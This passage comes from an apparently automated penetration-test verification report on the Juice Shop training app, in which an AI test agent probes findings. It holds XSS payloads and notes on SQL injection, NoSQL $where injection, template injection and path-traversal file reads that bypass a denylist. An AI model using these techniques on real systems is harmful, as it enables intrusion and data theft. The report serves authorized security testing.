**Attack · step 1** · `GET /track-result?id=%3Cimg%20src=x%20onerror=alert('vrf3b39a7b7'.concat('66cef18b'))%3E` as anonymous → 200, 9984 bytes, marker not executed, 44 requests

```text
Test agent: First browser_check of track-result page with XSS payload in id query
Verifier's observation: marker not executed
```

```http
GET /track-result?id=<img src=x onerror=alert('vrf3b39a7b7'.concat('66cef18b'))> HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

**Control · step 10** · `GET /track-result?id=%3Cimg%20src=x%20onerror=alert('vrf3b39a7b7'.concat('66cef18b'))%3E` as anonymous → 200, 9984 bytes, marker not executed, 44 requests

```text
Test agent: Repeat browser_check with marker payload, confirming no execution
Verifier's observation: marker not executed
```

```http
GET /track-result?id=<img src=x onerror=alert('vrf3b39a7b7'.concat('66cef18b'))> HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `frontend/src/app/track-result/track-result.component.ts|CWE-79` · files: `evidence/T-029-poc.har`, `evidence/T-029-order-id-rendered-as-trusted-html-http-1.png` · [test details](#details-t-029)

<a id="t-093"></a>
#### 🟦 T-093 · Product description stored without sanitization — models/product.ts:61

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2027-01-01 22:08 CET | [F-093](../assessment/appsec-assessment-juice-shop-standard.html#t-093) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /api/Products` | account-1 | 201, 300 bytes |
| 4 | `browser GET /#/search?q=vrfe5e13ef6-product` | anonymous | 200, 9984 bytes, marker not executed, 50 requests |
| 5 | `browser GET /#/product/59` | anonymous | 200, 9984 bytes, marker not executed, 50 requests |
| **7** | `GET /rest/products/search?q=vrfe5e13ef6-product` | anonymous | 200, 314 bytes |
| 10 | `browser GET /#/search?q=vrfe5e13ef6-product` | anonymous | 200, 9984 bytes, marker not executed, 50 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-093-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Attack · step 3** (carries the XSS payload) · `POST /api/Products` as account-1 → 201, 300 bytes

```http
POST /api/Products HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"name":"⟦vrfe5e13ef6⟧-product","description":"<script>alert('⟦vrfe5e13ef6⟧'.concat('9f4254a5'))</script>","price":10}

HTTP/1.1 201 Created
location: /api/Products/59
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":59,"name":"⟦vrfe5e13ef6⟧-product","description":"<script>alert('⟦vrfe5e13ef6⟧'.concat('9f4254a5'))</script>","price":10,"updatedAt":"2027-01-01T21:04:20.823Z","createdAt":"2027-01-01T21:04:20.823Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Attack · step 7** (carries the XSS payload) · `GET /rest/products/search?q=vrfe5e13ef6-product` as anonymous → 200, 314 bytes

```http
GET /rest/products/search?q=⟦vrfe5e13ef6-product⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"id":59,"name":"⟦vrfe5e13ef6-product⟧","description":"<script>alert('vrfe5e13ef6'.concat('9f4254a5'))</script>","price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01 21:04:20.823 +00:00","updatedAt":"2027-01-01 21:04:20.823 +00:00","deletedAt":null}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: the browser did not complete an unblocked execution attempt
verdict not accepted: the browser did not complete an unblocked execution attempt
```

</details>

Cross-run key `models/product.ts|CWE-79` · files: `evidence/T-093-poc.har`, `evidence/T-093-product-description-stored-without-sanitization-http-1.png` · [test details](#details-t-093)

<a id="t-027"></a>
#### ⚪ T-027 · Stored XSS — search-result.component.ts:113

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-79 · XSS | clear | 2027-01-01 22:11 CET | [F-027](../assessment/appsec-assessment-juice-shop-standard.html#t-027) |

Runtime test: no result. No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Products` | account-1 | 201, 247 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 4.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
```

</details>

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-027-poc.har` · [test details](#details-t-027)

<a id="t-025"></a>
#### ⚪ T-025 · Stored DOM XSS from feedback comment rendered — about.component.ts:120

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-79 · XSS | needs-attention | 2027-01-01 22:24 CET | [F-025](../assessment/appsec-assessment-juice-shop-standard.html#t-025) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /api/Feedbacks` | anonymous | 500, 2310 bytes |
| 4 | `GET /rest/captcha` | anonymous | 200, 48 bytes |
| 5 | `POST /api/Feedbacks` | anonymous | 401, 42 bytes |
| 6 | `GET /rest/captcha` | anonymous | 200, 48 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-025-poc.har`, `evidence/T-025-stored-dom-xss-from-feedback-comment-rendered-http-1.png` · [test details](#details-t-025)

<a id="t-026"></a>
#### ⚪ T-026 · Stored XSS — administration.component.ts:92

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-79 · XSS | needs-attention | 2027-01-01 22:26 CET | [F-026](../assessment/appsec-assessment-juice-shop-standard.html#t-026) |

Runtime test: no result. Agent's assessment: Attempted to create a feedback record containing the XSS payload with the required marker via POST /api/Feedbacks, using freshly fetched captcha id/answer pairs (unauthenticated and as account-1).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/captcha` | anonymous | 200, 47 bytes |
| 3 | `POST /api/Feedbacks` | anonymous | 401, 42 bytes |
| 4 | `GET /rest/captcha` | anonymous | 200, 48 bytes |
| 5 | `POST /api/Feedbacks` | anonymous | 401, 42 bytes |
| 6 | `GET /rest/captcha` | account-1 | 200, 47 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 5 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Attempted to create a feedback record containing the XSS payload with the required marker via POST /api/Feedbacks, using freshly fetched captcha id/answer pairs (unauthenticated and as account-1).

Cross-run key `frontend/src/app/administration/administration.component.ts|CWE-79` · files: `evidence/T-026-poc.har`, `evidence/T-026-stored-xss-http-1.png` · [test details](#details-t-026)

<a id="t-074"></a>
#### ⚪ T-074 · DOM XSS — last-login-ip.component.ts:40

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2027-01-01 22:22 CET | [F-074](../assessment/appsec-assessment-juice-shop-standard.html#t-074) |

Runtime test: no result. Agent's assessment: The lastLoginIp claim is set from the 'true-client-ip' request header in routes/saveLoginIp.ts, and when the httpHeaderXssChallenge is not enabled, the value is passed through security.sanitizeSecure(), which recursively applies sanitize-h….

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The lastLoginIp claim is set from the 'true-client-ip' request header in routes/saveLoginIp.ts, and when the httpHeaderXssChallenge is not enabled, the value is passed through security.sanitizeSecure(), which recursivel….

Cross-run key `frontend/src/app/last-login-ip/last-login-ip.component.ts|CWE-79` · [test details](#details-t-074)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-004"></a>
<details>
<summary>T-004 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on the email JSON field of POST /rest/user/login showed that an unbalanced single quote (appending ' to the email) produced a 500 engine error while the balanced counterpart ('') produced a normal 401, repeated twice (steps 2-3, 8-9). Double-quote and backtick controls (which are not SQL metacharacters in this dialect) showed no such break/balance difference, confirming the single-quote-specific break is due to the raw SQL string interpolation at routes/login.ts:34, matching the finding's described mechanism (email value closes the quoted literal in the raw SQL query).
```

**Other observations** (not verified)

```text
Double-quote and backtick controls produced no engine error, consistent with the query being a single-quoted SQL string literal as described.
Body content was withheld, so full JWT/account-takeover impact wasn't independently observed beyond status/engine-error difference, but this matches the expected proof form for SQL injection confirmation via the control-character probe.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-004 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-004: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no screenshot was cleared: its page text held a credential value or marker-file content, or could not be read).
```

</details>

<a id="details-t-005"></a>
<details>
<summary>T-005 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 16
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a SQL string literal at routes/search.ts:23, allowing
    a UNION SELECT to inject a marker value into the product result set, proving SQL injection via the search query.
- step: 20
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Concluded by the Verifier: confirmed from steps 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14; the test ended without a verdict from the test agent (stopped: action repetition allowance exhausted; no further execution).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-005 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-005 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-005: evidence review</summary>

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-011"></a>
<details>
<summary>T-011: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Variant variant-001 is scoped to GET /profile only. The eval() sink at routes/userProfile.ts:65 requires a username previously stored via POST /profile containing a #{...} expression (routes/updateUserProfile.ts:38). All attempts to plan or combine the required write were refused by the Verifier as out of scope for this GET-only variant (steps 2, 4, 5), and no recorded runtime evidence establishes that usernameXssChallenge is enabled or that a #{...} username is already stored for account-1. A plain GET /profile (step 7) returns a normal profile page with no sign of eval/SSTI behavior, which is expected since no #{...} username has been set. Without the prerequisite write (handled by another variant's run) there is no way to establish the stored malicious username and thus no way to observe eval() execution within this variant's scope. The finding cannot be confirmed or refuted from this variant alone.
```

**Other observations** (not verified)

```text
The eval() sink code at routes/userProfile.ts:65 is confirmed present in source and gated by usernameXssChallenge feature flag and a #{...} regex match on the stored username.
The write path (POST /profile -> routes/updateUserProfile.ts) that would establish the precondition is out of scope for this GET-only variant; it must be verified in its own run.
A baseline GET /profile as account-1 returned a normal 200 profile page with no indication of eval or SSTI artifacts, consistent with no malicious username being stored.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source at routes/userProfile.ts:41-65 confirms the eval() sink and the usernameXssChallenge gate, matching the mechanism trace.
QA interpretation from review 1. Step 2 (open). plan_test for POST write was refused as out of scope for variant-001 (GET /profile only).
QA interpretation from review 1. Step 4 (open). plan_test combining write-then-read semantics on GET was refused because observe_path/write controls don't apply to this GET-only boolean plan.
QA interpretation from review 1. Step 5 (open). Repeat POST plan again refused for same reason as step 2, confirming no write path is reachable within this variant's declared scope.
QA interpretation from review 2. Step 4 (observed). plan_test attempts to perform the required POST /profile write to establish the #{...} username were refused by the Verifier as out of scope for variant-001, which is scoped to GET /profile only.
QA interpretation from review 2. Step 7 (open). A plain GET /profile returns a normal 200 page with no sign of eval/SSTI, but since no #{...} username was ever stored in this variant's scope, this does not confirm or refute the sink; whether usernameXssChallenge is active was not checked via check_prerequisite despite being raised in round-1 feedback and no further correction rounds remain.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-052"></a>
<details>
<summary>T-052: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 21
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated by notevil as a JS expression; a harmless arithmetic expression should
    evaluate to a numeric result, proving code evaluation of request-controlled input.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The control-character probe (steps 4-19) showed engine errors for several metacharacter pairs but balanced counterparts raised the same errors, so no syntax-break signal isolates evaluation. The arithmetic expression_template experiment (steps 21-31) returned identical-length, non-computation-dependent responses (orderNo/paymentDue) for baseline, true and false arithmetic inputs across both repetitions, so no fresh computed value was ever reflected to confirm notevil actually evaluates orderLinesData as an expression that returns to the caller. Without any observable difference tied to the input's evaluated value, code execution cannot be confirmed nor ruled out from these responses alone; budget does not support further revision of the observation since no response field reflects the computation result. Earlier proof attempt was not accepted: the planned response observation cannot be compared (experiment of step 21)
```

**Other observations** (not verified)

```text
All responses to baseline and arithmetic orderLinesData payloads (true/false controls) returned identical 86-byte bodies containing only orderNo and paymentDue, which do not depend on the input's evaluated value.
Engine-error control-character probe found inconsistent break/balance behavior (steps 4-19): ${ pairs gave no engine_error on either side, while {{, <%, #{ pairs gave engine_error on both break and balance variants, so no isolated syntax-break signal was found.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 21 (observed). The arithmetic expression_template test correctly targeted the hypothesized sink (orderLinesData evaluated by notevil) with true/false numeric controls that would differ in value if reflected.
QA interpretation from review 1. Step 32 (open). Responses (orderNo/paymentDue) never reflect the computed arithmetic value, so no observable channel exists in this route to confirm or refute expression evaluation from these controls alone.
QA interpretation from review 1. Step 20 (observed). Control-character probe found engine errors for several metacharacter pairs but balanced counterparts also errored, so this did not isolate a syntax-break signal.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 37
  path: /profile
  hypothesis: 'username field is eval''d via pug template when wrapped in #{...}; injecting an arithmetic expression
    prefixed with the finding marker should compute server-side, proving code-evaluation injection (CWE-1336).'
```

**Test agent's explanation** (not proof)

```text
POST /profile sets username to a marker-prefixed pug SSTI payload #{expr}; the server evaluates the arithmetic expression server-side via eval() in routes/userProfile.ts:90. Boolean controls (multiplication vs addition expressions yielding different results) produced consistently different response lengths across two repeated rounds, proving code evaluation of attacker-controlled input distinct from mere template rendering.
```

**Other observations** (not verified)

```text
Control-character probe (steps 3-34) did not trigger engine errors, but the arithmetic expression template confirmed evaluation via stable two-class boolean split across repeated trials.
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-041-input-compiled-as-template-source-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Questions returned to the test agent within the existing limits.
QA interpretation from review 1. Step 1 (observed). POST with imageUrl pointing at callback listener returned 302 consistent with the authenticated path being reached, but callback_hit was false.
QA interpretation from review 1. Step 3 (observed). Retry POST also returned 302 with callback_hit false, exhausting identical write attempts.
QA interpretation from review 1. Step 5 (open). whoami shows profileImage still at default, inconsistent with both the success and catch branches of the handler, raising an unresolved question about whether the fetch code path executed for the tested identity.

The catch branch at line 32-33 sets profileImage to the raw url even on fetch failure, and the success branch sets it to the uploads path. After two POSTs, whoami (step 5) still shows the default.svg image, meaning neither branch executed for the account queried. This could mean loggedInUser resolved from req.cookies.token is a different identity than the one whoami (bearer-based) reports, so the test may not have verified the account it checked.
Follow-up question: Was the session cookie used in steps 1 and 3 guaranteed to belong to the same user id as the bearer token used in step 5's whoami call, and can you confirm by checking the uploads directory or the specific user row for the cookie's associated id rather than relying on whoami?

The callback listener never received a hit despite two attempts, and no network-level explanation (e.g., egress blocked, DNS/loopback restriction in the target's container) was confirmed or ruled out.
Follow-up question: Can you verify the callback listener is reachable from the target's network namespace using a known-good non-SSRF path (e.g., confirming the target can reach loopback at all), to distinguish network isolation from the control being absent?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-043"></a>
<details>
<summary>T-043 · location routes/dataErasure.ts:107: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
POST /dataerasure accepts a layout parameter that is path.resolve'd and rendered without effective sanitization (denylist checks only 'ftp','ctf.key','encryptionkeys' substrings). A traversal path '../../../../juice-shop/verifier-marker.txt' bypassed the denylist and the server rendered the marker file's content, confirmed by marker_read:true.
```

**Other observations** (not verified)

```text
Output is truncated to 100 chars plus '......' per the template rendering code path.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-043 · location routes/dataErasure.ts:104: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The /dataerasure route spreads req.body into res.render as layout options, with only a substring blacklist on 'ftp','ctf.key','encryptionkeys'. As account-1, POSTing layout=../verifier-marker.txt bypassed the blacklist and caused the server to render the marker file as a template, returning its content in the response (marker_read true), proving arbitrary file read via path traversal.
```

**Other observations** (not verified)

```text
Earlier attempts with absolute path and deeper traversal failed due to path resolution/file not existing; the working traversal depth depended on the views directory location.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-043: evidence review</summary>

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-http-1.png`, `evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-http-2.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- routes/dataErasure.ts:107: The presentation's explanation claims the recomposed panel now shows the full response excerpt 'including the body snippet [marker-file]......' verbatim, but the actual HTTP panel (image 1) Response section only shows status line and conte…
- routes/dataErasure.ts:107: The panel's 'Left out by the Verifier' note says the step-3 excerpt shown is not an exact quote from the recorded answer and that mark 2 is not present in the shown answer, but does not explain what the actual recorded answer says or why t…
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-http-1.png`, `evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-031"></a>
<details>
<summary>T-031: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires uploading a .zip whose internal entry names contain ../ traversal sequences, processed only if challenges.fileWriteChallenge is enabled (routes/fileUpload.ts:30-34). Step 2 shows the fileWriteChallenge is not in a solved/enabled state we could confirm, and check_prerequisite (step 7) reports this condition as not-observed. The http_request tool only lets us supply a filename and content-type for uploaded files; it auto-fills the file body with a marker payload and does not allow us to construct a genuine zip archive with crafted internal entry paths (the ../ traversal must be in the zip entry name, not the upload filename). Attempts to submit a crafted filename instead of a proper zip (steps 5-6) were refused because they didn't match the declared form:file input requirement. We therefore lack the capability to construct the actual malicious zip payload needed to exercise the vulnerable extraction code, and cannot confirm whether the extraction path (and its ineffective containment check) is reachable/enabled in this target configuration. No successful write or marker_read was achieved.
```

**Other observations** (not verified)

```text
Source at routes/fileUpload.ts:30-34 shows an ineffective containment check (absolutePath.includes(path.resolve('.'))) that does not enforce containment within uploads/complaints, consistent with the reported Zip Slip pattern.
fileWriteChallenge status could not be confirmed enabled via the Challenges API (step 2 returned empty/no matching challenge data).
The http_request tool does not support crafting a zip file with custom internal entry names, only a multipart filename/content-type, making it impossible to build the necessary malicious payload for this finding within the test harness.
Prerequisite read: GET /api/Challenges/?name=fileWriteChallenge, a request this finding's test needed but the assessment does not name (VER-047).
Runtime prerequisite fileWriteChallenge is enabled/solved, indicating extraction runs and is reachable: not-observed (recorded steps [2]).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Challenges API query for fileWriteChallenge returned empty data, giving no confirmation the challenge/feature flag is enabled in this target.
QA interpretation from review 1. Step 7 (open). check_prerequisite confirms fileWriteChallenge enablement is not-observed, so reachability of the vulnerable extraction branch in this deployment remains unconfirmed.
QA interpretation from review 1. Step 5 (observed). http_request tool refused a crafted filename-based payload because it did not match the declared form:file input, and the tool does not support embedding crafted ../ entry names inside a genuine zip archive body.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-038"></a>
<details>
<summary>T-038: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/:id/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 7
  path: /rest/products/:id/reviews
  hypothesis: The id path parameter is concatenated unsanitized into a $where JS predicate; injecting always-true/false
    expressions changes the review result set.
```

**Test agent's explanation** (not proof)

```text
The id path parameter is concatenated unsanitized into the $where JS predicate at showProductReviews.ts:36. Boolean injection controls with two true/false pairs, each repeated twice, produced a stable split: true predicates returned length 395 (same as baseline), false predicates returned length 30 (empty review list), confirming the injected JS expression is evaluated server-side and alters the query result set.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-038-8036f4dd05dd920b-nosql-where-injection-in-product-review-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-040"></a>
<details>
<summary>T-040: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
PATCH /rest/products/reviews uses req.body.id directly as a MongoDB filter with multi:true and no author check, as confirmed in source (updateProductReviews.ts:18). The Verifier's control-character probe on the id field showed an engine error with a broken $regex operator and no error with the balanced counterpart, confirming the value is interpreted as a live MongoDB query operator rather than literal data. This demonstrates the NoSQL operator injection primitive: an authenticated user (account-1) can supply an operator object as id that the backend evaluates as a query predicate instead of an exact-match id, enabling multi-document matches/updates across review ownership boundaries as described in the finding.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-2.png`, `evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-039"></a>
<details>
<summary>T-039: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/track-order/:id
